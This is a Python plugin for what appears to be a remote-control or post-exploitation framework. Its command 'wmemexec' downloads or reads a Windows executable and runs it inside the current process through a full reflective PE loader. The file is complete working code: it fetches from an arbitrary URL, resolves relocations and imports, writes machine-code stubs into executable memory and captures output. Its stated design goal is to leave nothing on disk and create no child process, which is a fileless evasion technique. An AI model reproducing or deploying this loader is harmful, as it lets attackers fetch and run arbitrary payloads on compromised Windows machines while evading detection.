import ctypes
import gzip
import hashlib
import io
import os
import struct
import time
import urllib.parse
import urllib.request
import zlib
PLUGIN = {
    "name": "Windows 内存执行 PE",
    "commands": ["wmemexec"],
    "platform": "windows",
    "risk": "R3",
    "description": "Read or download an EXE into memory and execute it in-process through a reflective PE loader without writing the EXE to disk or creating a child process",
    "write_disk": False,
}
_KEEP = []
def _win_path(value):
    text = str(value or "").strip() or "."
    return os.path.abspath(os.path.expanduser(text.replace("/", "\\")))
def _source(args):
    max_bytes = max(1, min(int(args.get("max_bytes", 128 * 1024 * 1024)), 512 * 1024 * 1024))
    mode = str(args.get("mode") or "").strip().lower()
    url = str(args.get("url") or args.get("download_url") or args.get("server_url") or "").strip()
    path = str(args.get("path") or args.get("local_path") or args.get("server_path") or args.get("file_path") or args.get("source") or "").strip()
    if not url and path.startswith(("http://", "https://")):
        url, path = path, ""
    if mode == "url" or (not mode and url):
        if not url:
            raise ValueError("url is required for url mode")
        parsed = urllib.parse.urlsplit(url)
        if parsed.scheme not in {"http", "https"} or not parsed.hostname:
            raise ValueError("url mode requires an http/https URL")
        with urllib.request.urlopen(urllib.request.Request(url), timeout=30) as response:
            data = response.read(max_bytes + 1)
        source = url
        selected_mode = "url"
    else:
        if mode not in {"", "path", "local"}:
            raise ValueError("mode must be path or url")
        if not path:
            raise ValueError("path or url is required")
        source = _win_path(path)
        with open(source, "rb") as handle:
            data = handle.read(max_bytes + 1)
        selected_mode = "path"
    if len(data) > max_bytes:
        raise ValueError(f"executable exceeds max_bytes ({max_bytes})")
    return selected_mode, source, data
def _decompress(data, args, max_bytes):
    mode = str(args.get("compression") or args.get("encoding") or "").strip().lower()
    if mode in {"", "none", "raw"}:
        return data
    try:
        if mode in {"zlib", "deflate"}:
            o = zlib.decompressobj()
            out = o.decompress(data, max_bytes + 1)
            if len(out) > max_bytes or o.unconsumed_tail:
                raise ValueError("decompressed too large")
            tail = o.flush()
            if len(out) + len(tail) > max_bytes:
                raise ValueError("decompressed too large")
            out += tail
        elif mode in {"gzip", "gz"}:
            with gzip.GzipFile(fileobj=io.BytesIO(data)) as g:
                out = g.read(max_bytes + 1)
                if len(out) > max_bytes or g.read(1):
                    raise ValueError("decompressed too large")
        else:
            raise ValueError("bad compression: " + mode)
    except ValueError:
        raise
    except Exception as exc:
        raise ValueError(f"decompression failed: {exc}") from exc
    return out
def _validate_pe(data):
    if len(data) < 64 or data[:2] != b"MZ":
        raise ValueError("not a PE executable")
    pe_offset = struct.unpack_from("<I", data, 0x3C)[0]
    if pe_offset + 24 > len(data) or data[pe_offset:pe_offset + 4] != b"PE\x00\x00":
        raise ValueError("invalid PE header")
    machine = struct.unpack_from("<H", data, pe_offset + 4)[0]
    expected = 0x8664 if struct.calcsize("P") == 8 else 0x14C
    if machine != expected:
        raise ValueError("PE architecture does not match the current Python process")
def _u32(data, offset):
    return struct.unpack_from("<I", data, offset)[0]
def _proc_addr(get_proc, module, name):
    buffer = ctypes.create_string_buffer(name if isinstance(name, bytes) else name.encode())
    return get_proc(ctypes.c_void_p(module), ctypes.cast(buffer, ctypes.c_void_p))
def _run_in_memory(data, timeout):
    is64 = struct.calcsize("P") == 8
    pe = _u32(data, 0x3C)
    nsec = struct.unpack_from("<H", data, pe + 6)[0]
    opt_size = struct.unpack_from("<H", data, pe + 20)[0]
    opt = pe + 24
    magic = struct.unpack_from("<H", data, opt)[0]
    if magic not in (0x10B, 0x20B):
        raise ValueError("unsupported PE optional header")
    entry = _u32(data, opt + 16)
    if magic == 0x20B:
        image_base = struct.unpack_from("<Q", data, opt + 24)[0]
        ndirs = _u32(data, opt + 108)
        dd = opt + 112
    else:
        image_base = _u32(data, opt + 28)
        ndirs = _u32(data, opt + 92)
        dd = opt + 96
    size_image = _u32(data, opt + 56)
    size_headers = _u32(data, opt + 60)
    if not size_image or size_image > 512 * 1024 * 1024:
        raise ValueError("invalid PE SizeOfImage")
    sections = []
    section_table = opt + opt_size
    for index in range(nsec):
        offset = section_table + index * 40
        vsize, vaddr, raw_size, raw_ptr = struct.unpack_from("<IIII", data, offset + 8)
        characteristics = _u32(data, offset + 36)
        sections.append((vaddr, vsize, raw_size, raw_ptr, characteristics))
    k = ctypes.WinDLL("kernel32", use_last_error=True)
    def bind(name, restype, argtypes):
        fn = getattr(k, name)
        fn.restype = restype
        fn.argtypes = argtypes
        return fn
    virtual_alloc = bind("VirtualAlloc", ctypes.c_void_p, [ctypes.c_void_p, ctypes.c_size_t, ctypes.c_uint32, ctypes.c_uint32])
    virtual_protect = bind("VirtualProtect", ctypes.c_int, [ctypes.c_void_p, ctypes.c_size_t, ctypes.c_uint32, ctypes.POINTER(ctypes.c_uint32)])
    load_library = bind("LoadLibraryA", ctypes.c_void_p, [ctypes.c_char_p])
    get_proc = bind("GetProcAddress", ctypes.c_void_p, [ctypes.c_void_p, ctypes.c_void_p])
    create_thread = bind("CreateThread", ctypes.c_void_p, [ctypes.c_void_p, ctypes.c_size_t, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_uint32, ctypes.POINTER(ctypes.c_uint32)])
    wait_object = bind("WaitForSingleObject", ctypes.c_uint32, [ctypes.c_void_p, ctypes.c_uint32])
    get_exit_code = bind("GetExitCodeThread", ctypes.c_int, [ctypes.c_void_p, ctypes.POINTER(ctypes.c_uint32)])
    terminate_thread = bind("TerminateThread", ctypes.c_int, [ctypes.c_void_p, ctypes.c_uint32])
    close_handle = bind("CloseHandle", ctypes.c_int, [ctypes.c_void_p])
    def alloc_raw(size, protection=0x04):
        address = virtual_alloc(None, size, 0x3000, protection)
        if not address:
            raise RuntimeError("VirtualAlloc failed")
        result = int(address)
        _KEEP.append(result)
        return result
    kernel32 = int(load_library(b"kernel32.dll") or 0)
    exit_thread_addr = int(_proc_addr(get_proc, kernel32, b"ExitThread") or 0)
    if not exit_thread_addr:
        raise RuntimeError("ExitThread lookup failed")
    exit_stub = alloc_raw(64, 0x40)
    if is64:
        exit_code_bytes = b"\x48\xB8" + struct.pack("<Q", exit_thread_addr) + b"\xFF\xE0"
        terminate_code_bytes = b"\x48\x89\xD1\x48\xB8" + struct.pack("<Q", exit_thread_addr) + b"\xFF\xE0"
    else:
        exit_code_bytes = b"\xB8" + struct.pack("<I", exit_thread_addr) + b"\xFF\xE0"
        terminate_code_bytes = b"\x8B\x44\x24\x08\x89\x44\x24\x04\xB8" + struct.pack("<I", exit_thread_addr) + b"\xFF\xE0"
    ctypes.memmove(exit_stub, exit_code_bytes, len(exit_code_bytes))
    terminate_stub = alloc_raw(64, 0x40)
    ctypes.memmove(terminate_stub, terminate_code_bytes, len(terminate_code_bytes))
    base = virtual_alloc(ctypes.c_void_p(image_base), size_image, 0x3000, 0x04)
    if not base:
        base = virtual_alloc(None, size_image, 0x3000, 0x04)
    if not base:
        raise RuntimeError("VirtualAlloc failed for PE image")
    base = int(base)
    _KEEP.append(base)
    ctypes.memmove(base, data, min(size_headers, len(data)))
    for vaddr, vsize, raw_size, raw_ptr, _ in sections:
        if not raw_size or raw_ptr >= len(data):
            continue
        copy_size = min(raw_size, len(data) - raw_ptr, max(0, size_image - vaddr))
        if copy_size:
            ctypes.memmove(base + vaddr, data[raw_ptr:raw_ptr + copy_size], copy_size)
    def ru32(address):
        return ctypes.c_uint32.from_address(address).value
    def directory(index):
        if index >= ndirs or dd + (index + 1) * 8 > size_headers:
            return 0, 0
        address = base + dd + index * 8
        return ru32(address), ru32(address + 4)
    delta = base - image_base
    if delta:
        rva, size = directory(5)
        offset = 0
        while rva and rva < size_image and offset + 8 <= size and rva + offset + 8 <= size_image:
            page, block = ru32(base + rva + offset), ru32(base + rva + offset + 4)
            if block < 8 or block > size - offset:
                break
            for item in range(8, block, 2):
                if rva + offset + item + 2 > size_image:
                    break
                entry_word = ctypes.c_uint16.from_address(base + rva + offset + item).value
                reloc_type = entry_word >> 12
                addr = base + page + (entry_word & 0xFFF)
                if reloc_type == 10:
                    value = ctypes.c_uint64.from_address(addr).value + delta
                    ctypes.c_uint64.from_address(addr).value = value & 0xFFFFFFFFFFFFFFFF
                elif reloc_type == 3:
                    value = ctypes.c_uint32.from_address(addr).value + delta
                    ctypes.c_uint32.from_address(addr).value = value & 0xFFFFFFFF
            offset += block
    import_rva, import_size = directory(1)
    if import_rva:
        if import_rva >= size_image:
            raise RuntimeError("invalid import directory RVA")
        position = import_rva
        import_limit = min(size_image, import_rva + (import_size or (size_image - import_rva)))
        while position + 20 <= import_limit:
            original_first, timestamp, forwarder, name_rva, first_thunk = (ru32(base + position + 4 * i) for i in range(5))
            if not (original_first or name_rva or first_thunk):
                break
            if name_rva >= size_image:
                raise RuntimeError("invalid import DLL name RVA")
            dll_name = ctypes.string_at(base + name_rva).decode("ascii", "replace")
            module = int(load_library(dll_name.encode()) or 0)
            if not module:
                raise RuntimeError(f"missing DLL: {dll_name}")
            thunk = base + (original_first or first_thunk)
            iat = base + first_thunk
            while True:
                entry_value = ctypes.c_uint64.from_address(thunk).value if is64 else ctypes.c_uint32.from_address(thunk).value
                if not entry_value:
                    break
                if is64:
                    by_ordinal = bool(entry_value & 0x8000000000000000)
                    value = entry_value & 0x7FFFFFFFFFFFFFFF
                else:
                    by_ordinal = bool(entry_value & 0x80000000)
                    value = entry_value & 0x7FFFFFFF
                function_name = b""
                if by_ordinal:
                    address = int(get_proc(ctypes.c_void_p(module), ctypes.c_void_p(value)) or 0)
                else:
                    function_name = ctypes.string_at(base + value + 2)
                    lowered = function_name.lower()
                    if lowered in {b"exitprocess", b"rtlexituserprocess"}:
                        address = exit_stub
                    elif lowered == b"terminateprocess":
                        address = terminate_stub
                    else:
                        address = int(_proc_addr(get_proc, module, function_name) or 0)
                if not address:
                    raise RuntimeError(f"missing import: {dll_name}!{function_name.decode('ascii', 'replace')}")
                if is64:
                    ctypes.c_uint64.from_address(iat).value = address
                else:
                    ctypes.c_uint32.from_address(iat).value = address
                step = 8 if is64 else 4
                thunk += step
                iat += step
            position += 20
    for vaddr, vsize, raw_size, _, characteristics in sections:
        section_size = min(vsize or raw_size, max(0, size_image - vaddr))
        if not section_size:
            continue
        if characteristics & 0x20000000:
            protection = 0x40 if characteristics & 0x80000000 else 0x20
        else:
            protection = 0x04 if characteristics & 0x80000000 else 0x02
        old_protection = ctypes.c_uint32()
        virtual_protect(ctypes.c_void_p(base + vaddr), section_size, protection, ctypes.byref(old_protection))
    tls_rva, _ = directory(9)
    if tls_rva:
        offset = tls_rva + (24 if is64 else 12)
        callbacks = ctypes.c_uint64.from_address(base + offset).value if is64 else ctypes.c_uint32.from_address(base + offset).value
        if callbacks:
            index = 0
            while True:
                callback = ctypes.c_uint64.from_address(callbacks + index * 8).value if is64 else ctypes.c_uint32.from_address(callbacks + index * 4).value
                if not callback:
                    break
                callback_type = getattr(ctypes, "WINFUNCTYPE", ctypes.CFUNCTYPE)
                callback_type(None, ctypes.c_void_p, ctypes.c_uint, ctypes.c_void_p)(callback)(ctypes.c_void_p(base), 1, None)
                index += 1
    if not entry:
        raise ValueError("PE has no entry point")
    wrapper = alloc_raw(64, 0x40)
    wrapper_code = b"\x48\x83\xEC\x28\xFF\xD1\x48\x83\xC4\x28\xC3" if is64 else b"\xFF\x54\x24\x04\xC2\x04\x00"
    ctypes.memmove(wrapper, wrapper_code, len(wrapper_code))
    create_pipe = k.CreatePipe; create_pipe.restype = ctypes.c_int
    create_pipe.argtypes = [ctypes.POINTER(ctypes.c_void_p), ctypes.POINTER(ctypes.c_void_p), ctypes.c_void_p, ctypes.c_uint32]
    get_std_handle = k.GetStdHandle; get_std_handle.restype = ctypes.c_void_p
    get_std_handle.argtypes = [ctypes.c_int]
    set_std_handle = k.SetStdHandle; set_std_handle.restype = ctypes.c_int
    set_std_handle.argtypes = [ctypes.c_int, ctypes.c_void_p]
    peek_named_pipe = k.PeekNamedPipe; peek_named_pipe.restype = ctypes.c_int
    peek_named_pipe.argtypes = [ctypes.c_void_p, ctypes.c_void_p, ctypes.c_uint32, ctypes.POINTER(ctypes.c_uint32), ctypes.POINTER(ctypes.c_uint32), ctypes.POINTER(ctypes.c_uint32)]
    read_file = k.ReadFile; read_file.restype = ctypes.c_int
    read_file.argtypes = [ctypes.c_void_p, ctypes.c_void_p, ctypes.c_uint32, ctypes.POINTER(ctypes.c_uint32), ctypes.c_void_p]
    old_stdout = get_std_handle(-11)
    old_stderr = get_std_handle(-12)
    pipe_read = ctypes.c_void_p()
    pipe_write = ctypes.c_void_p()
    pipe_ok = bool(create_pipe(ctypes.byref(pipe_read), ctypes.byref(pipe_write), None, 65536))
    if pipe_ok:
        set_std_handle(-11, pipe_write)
        set_std_handle(-12, pipe_write)
    output = bytearray()
    def drain_pipe():
        if not pipe_ok:
            return
        available = ctypes.c_uint32(0)
        if not peek_named_pipe(pipe_read, None, 0, None, ctypes.byref(available), None) or not available.value:
            return
        buffer = ctypes.create_string_buffer(min(available.value, 65536))
        read_count = ctypes.c_uint32(0)
        if read_file(pipe_read, ctypes.cast(buffer, ctypes.c_void_p), len(buffer), ctypes.byref(read_count), None) and len(output) < 1048576:
            output.extend(buffer.raw[:read_count.value][:1048576 - len(output)])
    thread_id = ctypes.c_uint32(0)
    thread = create_thread(None, 0, ctypes.c_void_p(wrapper), ctypes.c_void_p(base + entry), 0, ctypes.byref(thread_id))
    if not thread:
        if pipe_ok:
            set_std_handle(-11, old_stdout)
            set_std_handle(-12, old_stderr)
            close_handle(pipe_read)
            close_handle(pipe_write)
        raise RuntimeError("CreateThread failed")
    timed_out = False
    try:
        deadline = time.monotonic() + timeout
        while True:
            wait_result = wait_object(thread, 50)
            drain_pipe()
            if wait_result == 0:
                break
            if wait_result == 0x102 and time.monotonic() < deadline:
                continue
            timed_out = True
            terminate_thread(thread, 1)
            break
        for _ in range(5):
            drain_pipe()
            time.sleep(0.01)
    finally:
        if pipe_ok:
            set_std_handle(-11, old_stdout)
            set_std_handle(-12, old_stderr)
            close_handle(pipe_write)
    exit_code = ctypes.c_uint32(0)
    get_exit_code(thread, ctypes.byref(exit_code))
    close_handle(thread)
    if pipe_ok:
        drain_pipe()
        close_handle(pipe_read)
    raw_output = bytes(output)
    text = raw_output.decode("utf-8", errors="replace")
    if "\ufffd" in text:
        try:
            text = raw_output.decode("mbcs", errors="replace")
        except Exception:
            pass
    return {"exit_code": int(exit_code.value), "timed_out": timed_out, "output": text}
def run(runtime, args):
    try:
        mode, source, data = _source(args)
        expected = str(args.get("expected_sha256") or "").strip().lower()
        if expected and hashlib.sha256(data).hexdigest() != expected:
            raise ValueError("executable sha256 mismatch")
        max_bytes = max(1, min(int(args.get("max_bytes", 128 * 1024 * 1024)), 512 * 1024 * 1024))
        data = _decompress(data, args, max_bytes)
        _validate_pe(data)
    except Exception as exc:
        return {"ok": False, "error": str(exc)}
    try:
        timeout = max(0.5, min(float(args.get("timeout", 60)), 3600))
    except (TypeError, ValueError):
        return {"ok": False, "error": "timeout must be a number"}
    try:
        result = _run_in_memory(data, timeout)
    except Exception as exc:
        return {"ok": False, "error": f"in-memory execution failed: {exc}", "mode": mode, "source": source}
    text = str(result.get("output") or "")
    if text:
        runtime.emit(text.rstrip("\n"))
    timed_out = bool(result.get("timed_out"))
    exit_code = result.get("exit_code")
    if timed_out:
        runtime.emit(f"in-memory execution timed out after {timeout}s")
    output = {
        "ok": not timed_out and exit_code in (0, None),
        "mode": mode,
        "source": source,
        "size": len(data),
        "sha256": hashlib.sha256(data).hexdigest(),
        "memory_only": True,
        "in_process": True,
        "process_created": False,
        "loader": "windows-pe-reflective-inprocess",
        "exit_code": exit_code,
        "timed_out": timed_out,
    }
    if not output["ok"] and not text:
        output["error"] = f"PE thread exited with code {exit_code}"
    return output
